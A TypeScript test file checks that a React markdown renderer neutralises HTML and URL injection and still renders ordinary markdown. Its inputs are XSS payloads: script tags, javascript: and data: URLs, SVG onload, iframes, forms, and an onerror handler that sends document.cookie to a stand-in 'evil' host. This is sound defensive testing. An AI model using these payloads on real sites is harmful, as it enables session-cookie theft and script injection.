import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { MarkdownView } from '@/components/markdown-view';
import { markdownTableCell, markdownToPlainText } from '@/lib/markdown';

/** Renders through the same component the application uses. */
function render(markdown: string): string {
  return renderToStaticMarkup(createElement(MarkdownView, null, markdown));
}

describe('markdown rendering is inert', () => {
  it('does not emit a script element', () => {
    const html = render('<script>alert(document.cookie)</script>');
    expect(html).not.toContain('<script');
  });

  it('does not emit an event handler attribute', () => {
    // The canonical payload an assessor pastes into a PoC.
    const html = render('<img src=x onerror="fetch(`http://evil/`+document.cookie)">');
    expect(html.toLowerCase()).not.toContain('onerror');
    expect(html).not.toContain('<img src="x"');
  });

  it('strips a javascript: link URL', () => {
    const html = render('[click me](javascript:alert(1))');
    expect(html).not.toContain('javascript:');
  });

  it('strips a javascript: image source', () => {
    const html = render('![alt](javascript:alert(1))');
    expect(html).not.toContain('javascript:');
  });

  it('strips a data: URL that could carry HTML', () => {
    const html = render('[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)');
    expect(html).not.toContain('data:text/html');
  });

  it('strips an inline SVG payload', () => {
    const html = render('<svg onload="alert(1)"><script>alert(2)</script></svg>');
    expect(html).not.toContain('<svg');
    expect(html.toLowerCase()).not.toContain('onload');
  });

  it('strips an iframe', () => {
    expect(render('<iframe src="http://evil.example"></iframe>')).not.toContain('<iframe');
  });

  it('strips a style element and inline style attribute', () => {
    const html = render('<style>body{display:none}</style><b style="position:fixed">x</b>');
    expect(html).not.toContain('<style');
    expect(html).not.toContain('position:fixed');
  });

  it('neutralises a case-variant and whitespace-padded javascript URL', () => {
    const html = render('[a](JaVaScRiPt:alert(1))\n\n[b](\tjavascript:alert(1))');
    expect(html.toLowerCase()).not.toContain('javascript:');
  });

  it('does not add a form or input control', () => {
    const html = render('<form action="http://evil.example"><input name="x"></form>');
    expect(html).not.toContain('<form');
    expect(html).not.toContain('<input');
  });
});

describe('markdown rendering keeps legitimate content', () => {
  it('renders headings, emphasis and lists', () => {
    const html = render('# Title\n\nSome **bold** and *italic*.\n\n- one\n- two');
    expect(html).toContain('<h1>');
    expect(html).toContain('<strong>');
    expect(html).toContain('<em>');
    expect(html).toContain('<li>');
  });

  it('renders GFM tables', () => {
    const html = render('| a | b |\n| --- | --- |\n| 1 | 2 |');
    expect(html).toContain('<table>');
    expect(html).toContain('<td>');
  });

  it('renders a fenced code block with a language class', () => {
    const html = render('```sql\nSELECT 1;\n```');
    expect(html).toContain('<code');
    expect(html).toContain('language-sql');
  });

  it('highlights code without introducing unexpected attributes', () => {
    const html = render('```javascript\nconst x = 1;\n```');
    expect(html).toContain('hljs');
    expect(html.toLowerCase()).not.toContain('onmouseover');
  });

  it('marks external links noopener/noreferrer/nofollow', () => {
    const html = render('[docs](https://owasp.org)');
    expect(html).toContain('rel="noopener noreferrer nofollow"');
    expect(html).toContain('href="https://owasp.org"');
  });

  it('renders a payload as visible text rather than markup', () => {
    // The assessor still needs to *see* the payload in the writeup.
    const html = render('The payload was `<img src=x onerror=alert(1)>`.');
    expect(html).toContain('&lt;img');
  });
});

describe('markdown helpers', () => {
  it('flattens markdown to plain text', () => {
    const text = markdownToPlainText('# Title\n\nSome **bold** [link](https://x.example) text.');
    expect(text).toBe('Title Some bold link text.');
  });

  it('truncates long plain text', () => {
    expect(markdownToPlainText('a'.repeat(500), 50)).toHaveLength(50);
  });

  it('escapes pipes and newlines in interpolated values', () => {
    expect(markdownTableCell('a | b\nc')).toBe('a \\| b c');
  });

  it('neutralises wiki macro syntax in interpolated values', () => {
    // `{{...}}` is a live macro in Confluence and must not execute on paste.
    const escaped = markdownTableCell('{{malicious-macro}} and [link]');
    expect(escaped).not.toContain('{{malicious-macro}}');
    expect(escaped).toContain('\\{\\{');
    expect(escaped).toContain('\\[link\\]');
  });

  it('escapes backslashes, so a value cannot undo the escaping that follows', () => {
    // Without this, `\|` became `\\|`: a literal backslash followed by a live cell break.
    expect(markdownTableCell(String.raw`a\|b`)).toBe(String.raw`a\\\|b`);
    expect(markdownTableCell(String.raw`C:\temp`)).toBe(String.raw`C:\\temp`);
  });
});
